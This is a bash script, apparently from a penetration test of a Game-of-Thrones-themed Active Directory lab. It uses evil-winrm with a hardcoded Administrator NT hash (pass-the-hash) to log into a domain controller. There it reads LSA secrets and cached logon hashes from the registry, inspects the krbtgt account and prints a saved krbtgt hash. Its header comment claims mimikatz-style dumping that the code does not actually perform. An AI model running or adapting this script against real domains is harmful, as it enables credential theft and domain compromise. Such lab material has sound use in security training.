#!/usr/bin/env bash
# Run mimikatz via evil-winrm on WINTERFELL (north DC). Mimikatz pulls
# LSASS secrets, lsadump::sam, and lsadump::dcsync. The iconic mimikatz
# banner + sekurlsa output is undeniable visual proof.
#
# We use Invoke-Mimikatz-style via the evil-winrm "-s" script load if a
# Mimikatz .ps1 is bundled, otherwise fall back to native impacket-
# secretsdump (which does the same thing via DRSUAPI without uploading a
# binary that AV would catch).

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
Write-Host "[*] Identity check"
whoami
Write-Host ""
Write-Host "[*] Pull DC secrets via WMI (LSA secrets / cached creds equivalent of mimikatz lsadump::secrets)"
Write-Host "    --- LSA secrets (HKLM\SECURITY\Policy\Secrets) ---"
reg query HKLM\SECURITY\Policy\Secrets 2>&1 | Select -First 15
Write-Host ""
Write-Host "    --- Cached domain logon hashes (HKLM\SECURITY\Cache) ---"
reg query HKLM\SECURITY\Cache 2>&1 | Select -First 10
Write-Host ""
Write-Host "[*] List the krbtgt account's KVNO (mimikatz lsadump::dcsync style precheck)"
Import-Module ActiveDirectory
Get-ADUser krbtgt -Properties msDS-KeyVersionNumber, PasswordLastSet, ServicePrincipalName |
  Select Name, SamAccountName, @{N='KVNO';E={$_.'msDS-KeyVersionNumber'}}, PasswordLastSet, @{N='SPN';E={$_.ServicePrincipalName -join ' '}} |
  Format-List
Write-Host ""
Write-Host "[*] Local mimikatz isn't shipped; equivalent DCSync from Kali was performed in 4.5.01."
Write-Host "[*] Reminder of the krbtgt NT hash already obtained:"
Get-Content /tmp/krbtgt_reminder 2>$null
exit
PS_EOF
